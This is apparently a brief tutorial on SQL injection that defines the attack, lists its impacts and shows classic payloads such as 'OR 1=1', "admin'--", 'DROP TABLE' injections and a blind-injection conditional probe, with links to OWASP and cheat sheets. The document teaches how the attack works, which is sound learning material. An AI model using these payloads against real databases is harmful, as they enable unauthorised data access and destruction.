Any web application that has a SQL database can be vulnerable to SQL injection attacks, if the user input isn't validated.
Via client input, the attacker can injects a SQL statement and access the application's database. 
This attack is more attach in older applications that use PHP or ASP.

# Impacts

* Read sensitive data (spoof identities, for example)
* Modify information (Insert/Update/Delete)
* Perform administration operations
* In some cases, execute commands in the OS

# Examples

```
txtUserId = getRequestString("UserId");
txtSQL = "SELECT * FROM Users WHERE UserId = " + txtUserId;
```
__________________________________________________________________
UserId: 105 OR 1=1

**OR 1=1 is always TRUE**

The SQL statement will look like this:

```
SELECT * FROM Users WHERE UserId = 105 OR 1=1;
```
__________________________________________________________________
```
User Name: " or ""="
```
***OR ""="" is always TRUE***

The code at the server will create a valid SQL statement like this:

```
SELECT * FROM Users WHERE Name ="" or ""=""
```
__________________________________________________________________
```
User id: 105; DROP TABLE Suppliers
```

The SQL statement would look like this:

```
SELECT * FROM Users WHERE UserId = 105; DROP TABLE Suppliers;
```
__________________________________________________________________

Commenting the rest of the query might be useful

Username: admin'--
__________________________________________________________________

Both of them work by getting rid of stuff at the end of the query

ID: 10; DROP TABLE members /* 

ID:  10; DROP TABLE members --

__________________________________________________________________

If Statements are very important for  Blind SQL Injection:

```
if ((select user) = 'sa' OR (select user) = 'dbo') select 1 else select 1/0 (S) 
```

ps: This will divide by zero  if logged user is not "sa" or "dbo".

_________________________________________________________________________


# Resources

* https://www.veracode.com/security/sql-injection
* https://www.owasp.org/index.php/SQL_Injection
* https://www.w3schools.com/sql/sql_injection.asp
* https://www.acunetix.com/websitesecurity/sql-injection/
* https://www.guru99.com/learn-sql-injection-with-practical-example.html
* http://sqlfiddle.com

Cheatsheets:
* https://www.netsparker.com/blog/web-security/sql-injection-cheat-sheet/
* http://pentestmonkey.net/cheat-sheet/sql-injection/mysql-sql-injection-cheat-sheet
